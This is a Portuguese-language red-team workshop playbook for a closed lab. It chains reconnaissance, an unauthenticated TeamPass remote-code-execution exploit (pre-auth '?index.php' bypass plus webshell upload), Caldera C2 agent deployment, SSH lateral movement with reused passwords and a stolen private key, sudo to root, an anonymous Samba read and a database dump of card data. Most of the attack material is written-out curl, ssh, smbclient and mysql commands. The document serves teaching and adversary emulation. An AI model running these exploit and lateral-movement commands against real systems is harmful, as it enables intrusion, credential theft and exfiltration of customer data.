# Plano de operação — Red Team FreeBSD vs. BSDCorp

> **Diário da pesquisa**, publicado com edições mínimas (sem credenciais e sem caminhos pessoais). IPs e caminhos são os do lab original da palestra (FreeBSD em 192.168.122.215; BSDCorp em 192.168.150.43 e, depois, 192.168.122.43). No lab criado pelo `lab.sh`, o FreeBSD é 192.168.77.10 e a BSDCorp é 192.168.77.20. Arquivos internos citados e não publicados ficaram como registro histórico.

Este é o **playbook operacional** do workshop: o passo a passo para conduzir, a partir da VM
FreeBSD, a operação de red team contra a BSDCorp. Ele pega a cadeia técnica já validada em
`caso-de-uso.md` (passos 1–7) e a reorganiza como uma **operação conduzida por objetivo**, por
fases executáveis, orquestrada pelo Caldera e mapeada ao MITRE ATT&CK.

- `caso-de-uso.md` = *o que* acontece em cada máquina (a narrativa técnica, com evidência).
- **este arquivo** = *como conduzir* a operação ponta a ponta: foco, arsenal, fases, checklist
  de execução, pré-flight e critérios de sucesso.

Mesmo rigor do resto do projeto: cada ação traz comando real e, onde já há evidência, aponto o
selo (✅ validado / 🧩 vetor pronto, execução não capturada) herdado do `caso-de-uso.md`.

> **Regras de engajamento (lab fechado).** Todo o escopo é o laboratório que construímos:
> VM FreeBSD atacante (`192.168.122.215`, rede libvirt `default`) e VM-alvo `bsdcorp`
> (`192.168.150.43`, rede isolada `192.168.150.0/24`). Alvos, credenciais e dados são fictícios,
> gerados para o workshop (ver gabarito em `caso-de-uso.md`). Nada aqui sai do lab. Este é o
> contrato de escopo que um red team real assina antes de começar — e vale mostrar isso à
> audiência como parte do método, não como rodapé.

---

## 1. Foco da operação

**Objetivo primário (o "crown jewel"):** exfiltrar a tabela `clientes` do `banco-de-dados`
(nome, e-mail, número de cartão — dados fictícios). A operação *termina* quando esse dado sai do
perímetro interno pela mão do atacante.

**Objetivo pedagógico (por que a plateia está assistindo):** três teses, nesta ordem de
importância:

1. **FreeBSD é uma plataforma de red team completa** — recon, exploração web, C2 (Caldera),
   movimentação lateral e exfiltração, tudo tocado de uma máquina FreeBSD. O workshop prova isso
   fazendo, não afirmando.
2. **ATT&CK é o fio condutor** — cada ação da operação tem um ID de técnica. O mesmo ataque é
   lido como "exploração de app público" (T1190) *e* como "passo 2 da kill chain" *e* como "uma
   ability do Caldera". Essa tradução entre taxonomias é o conteúdo.
3. **Movimentação lateral é por credencial, não por falta de firewall.** A BSDCorp foi desenhada
   para isso (ver "Modelo de alcance" no `caso-de-uso.md`): uma vez dentro, tudo é alcançável por
   rede — cada máquina cai porque um erro de *configuração* entrega a chave da próxima. É a lição
   defensiva que a operação ofensiva torna visível.

**O que a operação NÃO é:** não é um scan de vulnerabilidades amplo (não vamos "achar tudo"), nem
uma demonstração de 0-days. É uma emulação de adversário com caminho definido e repetível — o que
o Caldera faz de melhor.

---

## 2. Metodologia: pentest, kill chain e ATT&CK são a mesma operação vista de três ângulos

Resposta à pergunta "faz sentido pensar como pentest?": **sim, as fases de pentest são a espinha
da operação** — mas uma operação de red team é mais larga que um pentest de vuln-assessment. O
pentest clássico vai até "exploração e prova"; o red team continua em C2, lateral, objetivo e
exfil, e amarra tudo a *táticas* do ATT&CK (as colunas da matriz). A tabela abaixo é a tradução,
e é também um slide pronto:

| Fase (pentest) | Fase da operação (kill chain) | Tática ATT&CK | O que é na BSDCorp | Passo do caso-de-uso |
|---|---|---|---|---|
| Reconhecimento | Recon | TA0043 Reconnaissance | Mapear a borda: `teampass-web` (`:8081`) e `vampi` (`:5000`, direto) | pré-1 |
| Análise de vuln. | Weaponization | — (análise, fora da matriz de execução) | Identificar Excessive Data Exposure (VAmPI) + RCE não autenticado por bypass de controle de acesso + upload irrestrito (TeamPass, GHSA-988j) | 1, 2a, 2b |
| Exploração | Acesso inicial | TA0001 Initial Access (T1190) | Bypass de controle de acesso pré-auth + flip de opções (2a) → upload de webshell → RCE (2b) no `teampass-web`, sem autenticação | 2a, 2b |
| — | Estabelecer C2 | TA0011 Command & Control (T1071) | Subir agente Sandcat no `teampass-web` | (novo) |
| Pós-exploração | Descoberta | TA0007 Discovery (T1046/T1082) | Enumerar a `net_interna` de dentro do pivô | 3 |
| Pós-exploração | Acesso a credenciais | TA0006 Credential Access (T1552.004) | Chave SSH sem passphrase no `workstation-ti` | 1, 4, 6a |
| Pós-exploração | Movimentação lateral | TA0008 Lateral Movement (T1021.004, T1078) | SSH por credencial reusada / chave | 3, 4, 5 |
| Pós-exploração | Coleta | TA0009 Collection (T1039, T1005) | Ler share Samba, achar `backup_db.conf` | 6 |
| Objetivo | Exfiltração | TA0010 Exfiltration (T1041/T1567) | Dump da tabela `clientes` | 7 |

> Ponto de palestra: as linhas "Weaponization/análise de vuln" não têm tática de *execução* no
> ATT&CK — o ATT&CK começa a contar quando o atacante toca o alvo. Isso explica por que análise de
> vulnerabilidade é trabalho de pentest mas "some" do mapa de emulação: o Caldera orquestra da
> linha T1190 para baixo.

---

## 3. Arsenal — ferramentas por fase (e o que roda nativo no FreeBSD)

O workshop é "FreeBSD como plataforma de red team", então *quais ferramentas rodam de fato no
FreeBSD* é conteúdo, não detalhe. Coluna de disponibilidade: ✅ base/port conhecido e usado no
projeto · ⚠️ existe port, **confirmar/compilar na VM antes da demo** · 🧩 planejado.

| Fase | Ferramenta | Port/origem FreeBSD | Disp. | Papel na operação |
|---|---|---|---|---|
| Recon | `nmap` | `security/nmap` | ✅ | Varredura de portas/serviços da borda e, de dentro, da `net_interna` |
| Recon | `curl` + `jq` | base / `textproc/jq` | ✅ | Interrogar `vampi:5000` (`/users/v1/_debug`, `/createdb`) e a tela de login do `teampass-web:8081`; parsear JSON |
| Recon web | `nuclei` | `security/nuclei` | ⚠️ | Templates p/ exposição de dados e injeção (confirmar port na VM); há template de painel exposto do TeamPass em `~/nuclei-templates/http/exposed-panels/teampass-panel.yaml` |
| Recon web | `ffuf` / `gobuster` | `www/ffuf` / `security/gobuster` | ⚠️ | Fuzz de endpoints se quisermos mostrar descoberta ativa |
| Interceptação | Burp Suite ou browser headless (Playwright) | app Java (não-port) / `www/py-playwright` | ⚠️ | **Não é mais necessário para o RCE** — a GHSA-988j é não autenticada e roda com `curl`. Útil só se quisermos demonstrar o login legítimo (TeamPass 3.1.x cifra a troca no `identify.php`). MCP `burp` configurado. |
| Exploração | `curl` (manual) | base | ✅ | O passo 2 inteiro (bypass pré-auth `?index.php` + `save_option_change` + upload) é via `curl` — não precisa de framework nem de login |
| Exploração | Metasploit | `security/metasploit` | ⚠️ | `is_known_pipename` p/ SambaCry (passo 6b); build é pesado no FreeBSD — testar cedo |
| C2 | **Caldera** + Sandcat | `security/caldera` (5.3.0_30) | ✅ | Orquestração, agente, abilities mapeadas a ATT&CK — já instalado |
| Lateral | `ssh` / `scp` | base `openssh` | ✅ | Passos 3, 4, 5 (também presente *no pivô*: `openssh-client` no Dockerfile) |
| Coleta | `smbclient` | `net/samba*` | ✅ | Passo 6a: leitura anônima do share |
| Exfil | cliente `mysql` | `databases/mysql-client` ou `mariadb*` | ✅ | Passo 7: dump da tabela `clientes` |

> **Decisão de arsenal a tomar na Fase 0:** o passo 2 (RCE) e os passos 3–7 (lateral/coleta/exfil)
> se fazem inteiros com `curl` + `ssh` + `smbclient` + `mysql` — tudo base ou port estável. O
> **Metasploit só é necessário para o 6b (SambaCry RCE)**, que é 🧩. Se o build do Metasploit no
> FreeBSD custar caro, o 6b pode ficar como "demonstração opcional / vídeo de backup" sem
> comprometer a operação principal (o `backup_db.conf` já sai pela leitura anônima 6a). Confirmar
> isto antes de prometer o 6b ao vivo.

---

## 4. Fases da operação (o roteiro que você vai testar)

Cada fase: **objetivo → comandos → critério de sucesso → tática ATT&CK**. Os IPs seguem a
convenção do `caso-de-uso.md`: o pivô (`teampass-web`) publicado em `http://192.168.122.1:8081/`;
a VAmPI publicada direto (sem proxy) em `http://192.168.122.1:5000/`; no fallback Docker no host,
os containers respondem pelo próprio IP de `net_dmz`. Na VM `bsdcorp`, a borda é a mesma via DNAT —
agora **duas** portas a encaminhar (`8081` e `5000`), não só uma.

### Fase 0 — Pré-flight (fazer ANTES de qualquer demo ao vivo)

Objetivo: garantir que o lab sobe e a borda responde. Esta fase existe porque três pendências
reais já nos morderam (ver `caso-de-uso.md`, "Pendências honestas").

```sh
# 1. VM bsdcorp de pé? (precisa do módulo tun carregado no host — ver readme.md)
#    Se a VM não subir, usar o fallback Docker no host (docker compose -p bsdcorp up -d).
# 2. Bordas alcançáveis DE DENTRO da VM FreeBSD (o proxy socat da borda já caiu antes):
curl -s -o /dev/null -w '%{http_code}\n' http://192.168.122.1:8081/        # teampass-web, espera 302 (install/install.php) ou 200
curl -s -o /dev/null -w '%{http_code}\n' http://192.168.122.1:5000/ui/     # vampi, espera 200 (Swagger)
# 3. Caldera no ar e API autenticando (ver config_caldera.md):
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:8888/            # UI do Caldera
# 4. Agente Sandcat compila para o alvo (Linux dos containers). Ver config_caldera_troubleshooting.md.
```

**Critério de sucesso:** resposta nas duas bordas a partir do FreeBSD + UI do Caldera acessível +
um comando de compilação de agente retornando um binário. Se qualquer um falhar, parar e consertar
aqui — não improvisar ao vivo.

### Fase 1 — Reconhecimento (TA0043)

Objetivo: enxergar só o que o atacante enxerga — duas bordas independentes. Nada da `net_interna`
é visível daqui.

```sh
# Superfície de portas da borda
nmap -sV -p- 192.168.122.1                         # na VM bsdcorp: nmap -sV 192.168.150.43
# Duas superfícies HTTP, em containers (e portas) diferentes — não há mais proxy entre elas
curl -s http://192.168.122.1:8081/            | head       # teampass-web: tela de login
curl -s http://192.168.122.1:5000/ui/                       # vampi: Swagger UI
curl -s http://192.168.122.1:5000/users/v1                  # vampi: endpoint da API, direto (sem /api)
```

**Critério de sucesso:** identificar as duas superfícies independentes (`teampass-web:8081`,
`vampi:5000`) e registrar que a rede interna é inalcançável daqui. **Tática:** T1595 (Active
Scanning).

### Fase 2 — Análise de vulnerabilidade (Weaponization)

Objetivo: das duas superfícies, qual entrega credencial e qual entrega execução de código — e como
elas se encadeiam (a credencial de uma abre a outra).

```sh
# (a) VAmPI — Excessive Data Exposure: dump de todos os usuários com senha em claro
curl -s http://192.168.122.1:5000/createdb                          # popula a base (cenário)
curl -s http://192.168.122.1:5000/users/v1/_debug | jq .            # -> admin/pass1, ana/pass1  ✅
# (b) TeamPass — 2a: bypass de controle de acesso pré-auth (?index.php) + flip de opções via
#     save_option_change (path_to_files_folder -> dir servido pela web; upload_all_extensions_file=1).
#     Sem login: curl -s "http://192.168.122.1:8081/sources/admin.queries.php?index.php" --data '<save_option_change...>'
# (c) TeamPass — 2b: upload do webshell (também sem auth, mesmo ?index.php)
curl -s -F "name=shell.php" \
     -F "file=@payload.png;filename=a.png;type=image/png" \
     "http://192.168.122.1:8081/sources/upload.files.php?index.php"
curl -s "http://192.168.122.1:8081/<path_to_files_folder>/shell.php?c=id"   # -> PWN:uid=...  🧩
```

**Critério de sucesso:** ter em mãos (a) a credencial `admin:pass1`/`ana:pass1` (para a
lateralização, passo 4) e (b) prova de execução de comando no `teampass-web` pelo RCE não
autenticado. **Táticas:** T1592/T1589 (recon de dados, passo 1); T1190 confirmado como vetor do
passo 2 (GHSA-988j, CWE-862/863/287/434/15). O `T1078` sai do passo 2 e vale só na lateralização.

### Fase 3 — Acesso inicial + C2 (TA0001 → TA0011)

Objetivo: converter o RCE pontual (`curl` único) num **acesso estável e orquestrável** — subir o
agente do Caldera no pivô. Este é o momento em que a operação deixa de ser "pentest manual" e vira
"operação Caldera".

> **Passo a passo resumido do uso do Caldera** (gerar agente → entregar no payload → operation →
> lateral): ver [`../manual_uso_caldera.md`](../../freeBSD-redteam/docs/manual_uso_caldera.md). Este plano é o *o quê* da
> operação BSDCorp; o manual é o *como* operacional do Caldera.

```sh
# No Caldera: gerar o one-liner de deploy do Sandcat (UI > agents, ou via API).
# Entregar via o mesmo upload do passo 2b (sem auth, ?index.php), agora com o one-liner no payload
# PHP (ex.: <?php system('<deploy-sandcat-oneliner>'); ?> em vez do marcador de teste 'PWN:'):
curl -s -F "name=sandcat.php" \
     -F "file=@sandcat_payload.png;filename=a.png;type=image/png" \
     "http://192.168.122.1:8081/sources/upload.files.php?index.php"
curl -s "http://192.168.122.1:8081/<path_to_files_folder>/sandcat.php"
```

Detalhes que importam: o `teampass-web` roda sobre `richarvey/nginx-php-fpm` — o processo PHP
executa como o usuário do php-fpm (não root; é esse usuário que precisa ter permissão de escrita no
diretório apontado por `path_to_files_folder` para o 2b funcionar). O container traz de propósito
`curl` e `openssh-client` (`docker/teampass/Dockerfile`) — ou seja, há cliente HTTP para baixar o
agente e cliente SSH para pivotar a partir daqui. O `teampass-web` é o **único** container
multi-homed (`net_dmz` + `net_interna` + `net_teampass_db`, `docker-compose.yml`; ponte `net_dmz`↔`net_interna`): o agente subir aqui coloca o Caldera
dentro da rede interna.

**Critério de sucesso:** um agente novo aparece na UI do Caldera com `paw` próprio, executando
como o usuário do php-fpm, com visão da `net_interna`. **Táticas:** T1190 (Initial Access) →
T1071 (C2).

> Status: 🧩 **todo o passo 2 (2a+2b) e o deploy do Sandcat via upload são vetor implementado, com
> RCE já obtido no lab mas sem captura passo a passo** — trocamos o antigo RCE sintético do
> `/diagnostico` (já ✅) por um RCE real e público (TeamPass 3.1.4.30, **GHSA-988j-pf6f-2m2r**: RCE
> não autenticado por bypass de controle de acesso pré-auth + upload irrestrito; ver `readme.md`,
> "Atualização (19/10/2026)"). Validado nesta sessão: build + clone na tag certa + app respondendo.
> Faltam: completar o wizard de instalação, capturar passo a passo o bypass 2a e o upload 2b, e só
> então o deploy do Sandcat.

### Fase 4 — Descoberta + credenciais + movimentação lateral (TA0007 / TA0006 / TA0008)

Objetivo: a partir do pivô, enumerar a interna e cair máquina a máquina **por credencial**. Daqui
pra frente, cada ação pode ser um `ssh` manual (para ensinar) *e* uma ability do Caldera (para
mostrar orquestração) — o workshop mostra os dois.

```sh
# Descoberta da net_interna de dentro do pivô (T1046)
nmap -sn 10.10.43.0/24            # ou varrer por nome via Docker DNS
# Lateral 1: credencial reusada (pass1 da VAmPI) -> workstation-financeiro (ana)   ✅
ssh ana@workstation-financeiro                       # senha: pass1
# Lateral 2: senha fraca -> workstation-ti (carlos), e a chave sem passphrase       🧩
ssh carlos@workstation-ti                            # senha: mudar123
cat ~/.ssh/id_ed25519                                # chave ed25519, sem passphrase (T1552.004)
# Lateral 3: a chave abre o servidor-backup com sudo NOPASSWD                        ✅
ssh -i /home/carlos/.ssh/id_ed25519 backupadm@servidor-backup
sudo whoami                                          # -> root
```

**Critério de sucesso:** shell em `workstation-financeiro`, posse da chave privada, e root no
`servidor-backup`. **Táticas:** T1046/T1082 (Discovery), T1552.004 (Credential Access), T1078 +
T1021.004 (Lateral Movement).

> Status: passo 3 (ana/pass1) ✅ validado 28/09. Passos 4 (carlos→chave) 🧩 e 5 (backup+sudo)
> ✅ do ensaio. Nota de ambiente real do passo 5: a permissão `0600` da chave montada depende do
> UID de `carlos` (1000) bater com o dono do bind-mount — reconferir na VM final.

### Fase 5 — Coleta (TA0009)

Objetivo: achar a credencial do objetivo final. Ela não está numa máquina com SSH — está num
share Samba aberto.

```sh
# Leitura anônima do share (guest ok = yes) -> backup esquecido com a senha do banco   ✅
smbclient -L //servidor-arquivos -N
smbclient //servidor-arquivos/myshare -N -c 'get backup_db.conf backup_db.conf'
cat backup_db.conf     # db_host=banco-de-dados / db_user=root / db_password=<senha de root do banco>
```

**Critério de sucesso:** o arquivo `backup_db.conf` em mãos, com a credencial de root do banco
(o gabarito exato está em `caso-de-uso.md`, "Gabarito de credenciais"). **Táticas:** T1039 (Data
from Network Shared Drive), T1005 (Data from Local System).

> Status: ✅ leitura anônima validada (ensaio, passo 6a). O caminho alternativo **6b — SambaCry
> (CVE-2017-7494) via `is_known_pipename`** demonstra *execução de código* no file server além da
> leitura, mas é 🧩 (não executado) e depende do Metasploit rodar no FreeBSD — ver nota de arsenal
> na Fase 0. As portas 445/139 **não** são publicadas no host: isto roda de dentro da `net_interna`.

### Fase 6 — Ação sobre o objetivo: exfiltração (TA0010)

Objetivo: usar a credencial coletada para ler e extrair a tabela `clientes`. Fim da operação.

```sh
# A senha de root do banco veio do backup_db.conf (reuso, sem rotação)                   ✅
mysql -h banco-de-dados -u root -p'<senha do backup_db.conf>' bsdcorp -e 'SELECT * FROM clientes;'
```

**Critério de sucesso:** a tabela `clientes` (3 registros fictícios: nome, e-mail, cartão) sai do
perímetro interno. **Táticas:** T1005 (coleta) → T1041/T1567 (exfiltração). **Objetivo primário
alcançado.**

> Status: ✅ validado (ensaio, passo 7). Quem chega no banco é quem obtém `backup_db.conf` — é o
> único caminho cabeado até o `banco-de-dados`, que não roda SSH.

---

## 5. A operação roda no Caldera (decisão) — modelo de emulação realista

> **Decisão (04/10/2026):** a operação é conduzida **pelo Caldera**, como emulação de adversário —
> não como pentest manual. Os comandos das Fases 1–6 deixam de ser "o roteiro" e passam a ser a
> **definição das abilities**. A execução à mão fica reduzida a um *smoke test por hop* (validar que
> cada salto funciona na VM antes de empacotá-lo numa ability) — não a uma operação paralela.
> Objetivo: ficar o mais perto possível de uma operação real.

### 5.1 O que o Caldera faz — e o que NÃO faz (isto é fidelidade, não limitação)

O Caldera orquestra o **pós-acesso**: ele roda abilities em agentes que **já existem**. Ele não faz
o acesso inicial. Num red team real o fluxo é: *exploit → dropa o agente de C2 → o C2 assume*. Logo:

- **Fases 1–2 (recon + análise de vuln) e o RCE da Fase 3** são o **bootstrap** que antecede a
  operação Caldera — feitos por fora (curl/browser), exatamente como um operador real faria antes
  de ter C2. Não espere o Caldera "executar" o bypass pré-auth 2a nem o upload 2b.
- A operação Caldera **começa no instante em que o agente #1 sobe no `teampass-web`**. Daí em
  diante, tudo é ability.

Ponto de palestra forte: mostrar essa fronteira (exploit manual → C2 assume) ensina à audiência o
que o Caldera é e o que ele não é — e por que emulação de adversário ≠ scanner de vulnerabilidade.

### 5.2 Topologia de agentes — o modelo mais próximo do real

Numa op real o operador **dropa um agente em cada host com shell** que ele controla, para ter C2
persistente e ver a rede como um grafo. Replicamos isso:

| Host | Agente? | Como sobe | Observação |
|---|---|---|---|
| `teampass-web` | **#1** (usuário do php-fpm) | bootstrap via RCE não-auth GHSA-988j (bypass 2a + upload 2b) | o pivô, ponte `net_dmz`↔`net_interna`; porta de entrada da interna |
| `workstation-financeiro` | **#2** | ability de lateral (ssh `ana`/`pass1`) dropa novo Sandcat | re-deploy = novo `paw` no Caldera |
| `workstation-ti` | **#3** | ability de lateral (ssh `carlos`) dropa Sandcat | aqui também se coleta a chave privada |
| `servidor-backup` | **#4** (root via sudo) | ability de lateral (ssh por chave) dropa Sandcat | troféu lateral |
| `servidor-arquivos` (Samba) | **não** | — | é um *serviço*, sem shell pro atacante (salvo 6b/SambaCry). Lido *de fora* por uma ability de coleta |
| `banco-de-dados` (MariaDB) | **não** | — | é um *serviço*. Exfiltrado *de fora* por uma ability que roda o cliente `mysql` de um agente vizinho |

Resultado no Caldera: **4 paws**, cada salto lateral registrado como "novo agente deployado" —
o grafo que um operador real veria. Os dois hosts-serviço não recebem agente porque, na vida real,
você não tem shell num container de banco/Samba; você os ataca *a partir* de um host que você já
controla. (Se executarmos o **6b/SambaCry**, aí sim o `servidor-arquivos` ganharia RCE e poderia
receber um 5º agente — é o diferencial pedagógico desse passo opcional.)

### 5.3 Como o Caldera faz o salto lateral

Cada ability de lateral, rodando no agente de origem, faz: `ssh <cred> <próximo-host> '<baixa e
executa o Sandcat>'`. Isso é mais fiel do que "rodar um comando remoto e voltar", porque deixa C2
persistente no próximo host (novo paw). As credenciais (`pass1`, `mudar123`, a chave) entram como
**facts** do Caldera, coletados por abilities anteriores — é assim que o Caldera encadeia descoberta
→ credencial → uso, sem hardcode.

### 5.4 Prerequisito honesto que a realidade impõe: tooling nos agentes

Para as abilities de **coleta (6a, `smbclient`)** e **exfil (7, cliente `mysql`)** rodarem a partir
de um agente, o host desse agente precisa ter esses binários. Hoje as workstations provavelmente
**não** os têm. Duas saídas, ambas defensáveis — **decisão a tomar antes de construir as abilities**:

- **(a) Pré-instalar** `smbclient`/`mysql-client` nas imagens dos hosts que vão rodar essas
  abilities. Mais simples; menos fiel (o alvo normalmente não tem as ferramentas do atacante).
- **(b) "Bring your own tooling":** a ability entrega um binário estático como **payload** do
  Caldera e o executa. Mais trabalho; é o que um atacante real faz e rende uma história melhor na
  palestra. **Recomendada** para maximizar realismo.

### 5.5 Abilities e adversary profile a construir

Encadeadas num **adversary profile** *"BSDCorp lateral chain"*, na ordem das táticas. `platforms:
linux` (e `freebsd` onde fizer sentido — os agentes já compilam p/ FreeBSD,
`config_caldera_troubleshooting.md`). Cada ability leva o `technique_id` preenchido, então o
relatório sai mapeado ao ATT&CK automaticamente.

| Ability | Núcleo | technique_id | Fase | Produz fact |
|---|---|---|---|---|
| `bootstrap-agent-teampass` | bypass pré-auth (2a) + upload do webshell (2b) + deploy Sandcat (fora do profile; é o gatilho) | T1190→T1071 | 3 | agente #1 |
| `discovery-net-interna` | enum da interna por nome/varredura | T1046/T1082 | 4 | hosts |
| `creds-dump-vampi` | `curl .../_debug` → `admin:pass1` | T1589 | 2→4 | `pass1` |
| `lateral-deploy-ana` | ssh `ana` + dropa Sandcat | T1021.004/T1078 | 4 | agente #2 |
| `creds-read-privkey` | `cat ~carlos/.ssh/id_ed25519` | T1552.004 | 4 | chave |
| `lateral-deploy-backup` | ssh por chave + `sudo`; dropa Sandcat | T1021.004/T1078 | 4 | agente #4 (root) |
| `collect-smb-share` | `smbclient -N ... get backup_db.conf` | T1039 | 5 | senha do banco |
| `exfil-db-clientes` | `mysql ... SELECT * FROM clientes` | T1005/T1041 | 6 | **objetivo** |

O Caldera registra cada execução (saída, sucesso/falha, técnica) e permite **re-executar a operação
inteira de forma determinística** — fechando o ciclo "framework (ATT&CK) → ação (ability) →
evidência", que é o fio condutor do workshop.

> Status: 🧩 **planejado** — nenhuma ability/adversary existe ainda; esta é a construção central da
> fase de operação. Pré-requisitos já satisfeitos: Caldera instalado e autenticando
> (`config_caldera.md`); agentes compilando p/ Linux e FreeBSD
> (`config_caldera_troubleshooting.md`).

> **Ordem de construção sugerida (para não depurar lab e Caldera ao mesmo tempo):** fazer **uma vez**
> o smoke test manual de cada hop na VM (a maioria já é ✅) → só então empacotar em ability →
> validar a ability isolada → encadear no adversary → rodar a operação inteira. Não é "operação
> manual primeiro"; é validar o degrau antes de automatizá-lo.

---

## 6. Checklist de execução (operação Caldera-first, em ordem)

Três blocos: **pré-flight** → **smoke test manual por hop** (validar o degrau) → **construção e
execução no Caldera** (a operação de verdade). Os ✅ já têm evidência; o foco desta rodada é a
camada Caldera.

**Bloco A — Pré-flight (F0)**
- [ ] VM `bsdcorp` sobe (ou fallback Docker) — módulo `tun` carregado no host
- [ ] Borda `http://192.168.122.1:8081/` responde `200` **de dentro da VM FreeBSD** (proxy socat)
- [ ] Caldera no ar, UI/API autenticando
- [ ] Sandcat compila p/ Linux (alvo) e FreeBSD (atacante)
- [ ] **Decisão tooling** (seção 5.4): pré-instalar clientes **(a)** vs. payload "bring your own" **(b)**
- [ ] **Decisão 6b/SambaCry**: dentro do escopo (Metasploit roda no FreeBSD?) ou opcional/vídeo

**Bloco B — Smoke test manual (uma vez, para validar cada degrau antes de automatizar)**
- [ ] **F1** Duas superfícies mapeadas (`teampass-web:8081`, `vampi:5000`); interna confirmada inalcançável de fora
- [ ] **F2** `admin:pass1`/`ana:pass1` extraído da VAmPI ✅ · bypass pré-auth + flip de opções (2a) 🧩 · upload do webshell → RCE (2b) 🧩
- [ ] **F4** `ssh ana` (pass1) ✅ · `ssh carlos` + leitura da chave 🧩 · `ssh backupadm` + `sudo` ✅
- [ ] **F5** `backup_db.conf` lido via Samba anônimo ✅
- [ ] **F6** Dump da tabela `clientes` ✅
- [ ] (opc.) **6b** SambaCry RCE via `is_known_pipename` 🧩

**Bloco C — Operação no Caldera (o entregável)**
- [ ] 🧩 **Bootstrap:** agente Sandcat #1 deployado via RCE não-auth GHSA-988j (bypass 2a + upload 2b), visível no Caldera **(teste-chave)**
- [ ] 🧩 Abilities construídas (tabela 5.5), cada uma com `technique_id` e validada isolada
- [ ] 🧩 Lateral com **deploy de novo agente** por hop: paws #2 (ana), #3 (carlos), #4 (backup/root)
- [ ] 🧩 Abilities de coleta/exfil rodando de um agente (com o tooling resolvido na decisão do Bloco A)
- [ ] 🧩 Abilities encadeadas no adversary **"BSDCorp lateral chain"**
- [ ] 🧩 **Operação inteira executada ponta a ponta pelo Caldera**, com relatório mapeado ao ATT&CK

---

## 7. Pendências e riscos pré-operação (ler antes de agendar a demo)

Herdadas do `caso-de-uso.md` + específicas desta fase. São os pontos que podem quebrar a operação
ao vivo:

1. **Proxy da borda (bloqueador de F0).** O acesso FreeBSD → `teampass-web` depende do
   encaminhamento `socat` no host, que já caiu antes (commits `454394e`, `72b1b5d`) — e agora
   precisa encaminhar **duas** portas (`8081` e `5000`, não mais uma só). **Revalidar as duas
   bordas de dentro da VM FreeBSD** é o primeiro item do pré-flight — sem isso, nada começa.
2. **Módulo `tun` / VM isolada (bloqueador de F0).** A VM `bsdcorp` não subiu em 28/09 por falta do
   módulo `tun` após upgrade de kernel sem reboot. Decidir: rodar na VM isolada (ideal, é a
   narrativa de rede real) ou no fallback Docker no host (já validado, mas não demonstra o
   isolamento de rede). Reboot do host resolve o `tun`.
3. **Deploy do agente Caldera (maior incógnita técnica, agora com um passo extra).** A Fase 3 —
   subir o Sandcat via RCE não-auth GHSA-988j (bypass 2a + upload 2b) — nunca foi executada, e o
   próprio passo 2 completo (ver `caso-de-uso.md`) ainda não tem evidência capturada passo a passo:
   falta completar o wizard de instalação do TeamPass e capturar o bypass + flip de opções + upload.
   O login de `ana`/`pass1` não entra aqui (a 988j é não autenticada) — fica na lateralização. É o
   teste mais importante desta rodada porque é o que separa "pentest manual" de
   "operação Caldera". Testar isoladamente antes de ensaiar a cadeia inteira.
4. **Metasploit no FreeBSD (risco de escopo, não bloqueador).** O 6b (SambaCry) depende do
   `security/metasploit` compilar/rodar na VM. Se custar caro, rebaixar 6b para "opcional/vídeo" —
   a operação principal não depende dele (o `backup_db.conf` sai pelo 6a).
5. **Inconsistência do diagrama (coerência narrativa).** `readme.md` descreve o `servidor-backup`
   como "chega em qualquer lugar"; o `docker-compose.yml` só cabeia a chave para o próprio
   `servidor-backup`. A operação segue o que está **cabeado** (passos 6–7 chegam ao banco pela
   credencial vazada, não pela chave). Decidir antes da palestra: corrigir o texto/diagrama **ou**
   cabear de fato a distribuição da chave. Ver `caso-de-uso.md`, "Pendências honestas", item 2.
6. **UID do bind-mount (passo 5).** A permissão `0600` da chave montada dependeu do UID de `carlos`
   (1000) coincidir com o dono do bind-mount — não é garantia do Docker. Reconferir na VM final.

## Referências

- Cadeia técnica e evidências: `caso-de-uso.md` (este diretório) e `ensaio_local_docker.md`.
- Cronograma macro (Semanas 1–8): `plano-de-acao.md` (raiz).
- Por que Caldera + avisos de segurança do upstream: `caldera_objetivo.md`.
- Instalação/config do Caldera na VM e bugs resolvidos: `config_caldera.md`,
  `config_caldera_troubleshooting.md`.
- Arquitetura da BSDCorp (redes, dual-homing, diagrama): `readme.md` (este diretório).
- Mapeamento ATT&CK: `referencias.md` (raiz).
